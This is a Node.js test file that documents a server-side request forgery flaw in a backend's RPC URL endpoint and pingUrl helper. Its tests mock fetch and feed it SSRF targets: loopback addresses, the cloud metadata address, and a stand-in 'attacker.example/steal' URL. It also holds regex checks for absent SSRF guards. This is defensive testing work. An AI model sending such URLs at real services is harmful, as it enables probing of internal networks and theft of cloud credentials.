/**
 * CodeQL: js/request-forgery (CWE-918 / SSRF)
 *
 * TDD phase 1 — vulnerability evidence (must PASS on current code).
 */
'use strict';

const { describe, it, before, after } = require('node:test');
const assert = require('node:assert/strict');
const { readSource } = require('./helpers');

describe('js/request-forgery — vulnerability evidence', () => {
  describe('static: user input reaches outbound fetch', () => {
    it('rpcUrls POST takes req.body.url and passes it to pingUrl on mainnet', () => {
      const src = readSource('backend/routes/rpcUrls.js');
      assert.match(src, /const\s*\{\s*url\s*\}\s*=\s*req\.body/);
      assert.match(src, /pingUrl\(\s*trimmed\s*\)/);
      assert.match(
        src,
        /startsWith\('http:\/\/'\)|startsWith\("http:\/\/"\)/,
        'only scheme check exists today — not a host allowlist'
      );
      assert.equal(
        /allowlist|isPrivate|blocklist|ssrf|isIpAddress|isLocal/i.test(src),
        false,
        'rpcUrls.js must currently lack SSRF host guards (vuln evidence)'
      );
    });

    it('rpcUrls ping handler fetches stored (formerly user-supplied) URL', () => {
      const src = readSource('backend/routes/rpcUrls.js');
      assert.match(src, /pingUrl\(\s*rpcUrl\.url\s*\)/);
    });

    it('pingUrl performs fetch(url) with caller-controlled url argument', () => {
      const src = readSource('backend/utils/rpcProvider.js');
      assert.match(
        src,
        /const pingUrl = async \(url\) =>/,
        'pingUrl must accept a raw url string'
      );
      assert.match(
        src,
        /fetch\(\s*url\s*,/,
        'pingUrl must call fetch(url) — CodeQL js/request-forgery sink'
      );
      assert.equal(
        /allowlist|private|link-local|169\.254|isSSR[Ff]/i.test(src),
        false,
        'rpcProvider.pingUrl must currently lack SSRF protections'
      );
    });
  });

  describe('practical: pingUrl issues HTTP to arbitrary hosts including loopback', () => {
    let pingUrl;
    let originalFetch;
    const fetchCalls = [];

    before(() => {
      originalFetch = global.fetch;
      global.fetch = async (url, init) => {
        fetchCalls.push({ url: String(url), init });
        return {
          json: async () => ({ jsonrpc: '2.0', id: 1, result: '0x1' }),
        };
      };
      delete require.cache[require.resolve('../../backend/utils/rpcProvider')];
      ({ pingUrl } = require('../../backend/utils/rpcProvider'));
    });

    after(() => {
      global.fetch = originalFetch;
      delete require.cache[require.resolve('../../backend/utils/rpcProvider')];
    });

    it('accepts http://127.0.0.1/ (loopback SSRF target)', async () => {
      fetchCalls.length = 0;
      const ok = await pingUrl('http://127.0.0.1:9/internal-health');
      assert.equal(ok, true);
      assert.equal(fetchCalls.length, 1);
      assert.equal(fetchCalls[0].url, 'http://127.0.0.1:9/internal-health');
    });

    it('accepts http://169.254.169.254/ (cloud metadata SSRF target)', async () => {
      fetchCalls.length = 0;
      const ok = await pingUrl('http://169.254.169.254/latest/meta-data/');
      assert.equal(ok, true);
      assert.equal(fetchCalls.length, 1);
      assert.match(fetchCalls[0].url, /169\.254\.169\.254/);
    });

    it('accepts http://[::1]/ (IPv6 loopback)', async () => {
      fetchCalls.length = 0;
      const ok = await pingUrl('http://[::1]/');
      assert.equal(ok, true);
      assert.equal(fetchCalls[0].url, 'http://[::1]/');
    });

    it('accepts attacker-controlled external host with no allowlist check', async () => {
      fetchCalls.length = 0;
      const target = 'https://attacker.example/steal?x=1';
      const ok = await pingUrl(target);
      assert.equal(ok, true);
      assert.equal(fetchCalls[0].url, target);
    });
  });

  describe('logical: data-flow matches CodeQL js/request-forgery', () => {
    it('source (req.body.url) → sink (fetch) with only http(s) prefix validation', () => {
      const route = readSource('backend/routes/rpcUrls.js');
      const provider = readSource('backend/utils/rpcProvider.js');

      assert.ok(route.includes('req.body'));
      assert.ok(route.includes('url'));

      const hasSchemeCheck =
        route.includes("startsWith('http://')") ||
        route.includes('startsWith("http://")');
      const hasHostAllowlist =
        /ALLOWED_RPC|RPC_HOST_ALLOW|hostnameAllow/i.test(route + provider);
      assert.equal(hasSchemeCheck, true);
      assert.equal(hasHostAllowlist, false);

      assert.ok(/fetch\(\s*url\s*,/.test(provider));
    });

    it('super_admin auth does not remove SSRF — CodeQL still flags request forgery', () => {
      const route = readSource('backend/routes/rpcUrls.js');
      assert.match(route, /requireSuperAdmin/);
      assert.equal(
        /dns\.lookup|net\.isIP|ipaddr|private.*ip|block.*host/i.test(route),
        false
      );
    });
  });
});
